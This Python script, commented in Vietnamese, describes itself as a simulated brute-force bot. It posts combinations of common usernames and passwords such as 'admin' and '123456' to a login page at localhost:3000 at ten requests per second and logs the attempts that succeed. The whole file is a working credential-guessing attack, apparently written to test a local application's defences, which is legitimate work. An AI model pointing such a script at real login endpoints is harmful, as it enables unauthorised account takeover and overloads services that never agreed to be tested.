"""
Bot Brute Force - Mô phỏng bot tấn công brute force vào trang đăng nhập
Bot này sẽ gửi nhiều requests liên tục với username/password khác nhau
"""

import requests
import time
from datetime import datetime

# Cấu hình
BASE_URL = "http://localhost:3000"
LOGIN_URL = f"{BASE_URL}/login"
DELAY = 0.1  # Rất nhanh - 10 requests/giây
NUM_ATTEMPTS = 200

# Danh sách username/password để thử
USERNAMES = [
    "admin", "administrator", "root", "user", "test",
    "admin123", "password", "123456", "qwerty", "letmein"
]

PASSWORDS = [
    "admin", "password", "123456", "admin123", "root",
    "qwerty", "letmein", "welcome", "password123", "admin1234"
]

def brute_force_login(username, password):
    """Thử đăng nhập với username/password"""
    try:
        data = {
            'username': username,
            'password': password
        }
        headers = {
            'User-Agent': 'BruteForceBot/1.0',
            'Content-Type': 'application/x-www-form-urlencoded'
        }
        
        response = requests.post(LOGIN_URL, data=data, headers=headers, timeout=5)
        
        status = "SUCCESS" if response.status_code == 200 else "FAILED"
        print(f"[{datetime.now()}] {status} - Username: {username}, Password: {password} - Status: {response.status_code}")
        
        return response.status_code == 200
    except Exception as e:
        print(f"[{datetime.now()}] Error: {e}")
        return False

def main():
    """Chạy bot brute force"""
    print(f"[BOT] Bat dau Bot Brute Force - Se thu {NUM_ATTEMPTS} lan dang nhap")
    print(f"[BOT] Target: {LOGIN_URL}")
    print(f"[BOT] Delay: {DELAY} giay ({1/DELAY:.1f} requests/giay)\n")
    
    attempt = 0
    for username in USERNAMES:
        for password in PASSWORDS:
            if attempt >= NUM_ATTEMPTS:
                break
            
            brute_force_login(username, password)
            attempt += 1
            
            # Delay ngắn (bot nhanh)
            if attempt < NUM_ATTEMPTS:
                time.sleep(DELAY)
        
        if attempt >= NUM_ATTEMPTS:
            break
    
    print(f"\n[OK] Hoan thanh! Da thu {attempt} lan dang nhap")

if __name__ == "__main__":
    main()
